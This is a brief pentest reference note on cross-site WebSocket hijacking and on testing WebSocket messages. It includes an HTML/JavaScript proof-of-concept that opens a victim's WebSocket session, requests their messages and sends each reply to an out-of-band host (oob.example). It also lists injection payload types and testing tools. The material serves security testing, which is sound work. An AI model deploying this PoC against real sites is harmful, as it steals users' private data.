# websocket-xss — Reference: CSWSH PoC, message testing

Load on demand. PortSwigger WebSockets topic, WSTG-CLNT-10, CWE-346 (origin validation).

## CSWSH PoC (local page, own session)

```html
<script>
var ws = new WebSocket("wss://app.target.com/chat");
ws.onopen = () => ws.send(JSON.stringify({action:"get_messages"}));
ws.onmessage = e => fetch("http://oob.example/?d="+encodeURIComponent(e.data));
</script>
```
101 handshake from a foreign origin with cookies = CSWSH.

## Message testing

- Replay/modify frames in Burp WebSocket Repeater.
- Injection payloads in WS JSON fields (same as HTTP: SQLi quotes, XSS tags, cmd).
- Check receiving clients' rendering (DOM sink) — XSS over WS.

## Tools

Burp (WS history/Repeater), wscat (`npm i -g wscat`), headless chromium, collaborator.

## Best-in-field reading

See `../RESOURCES.md` (xss).
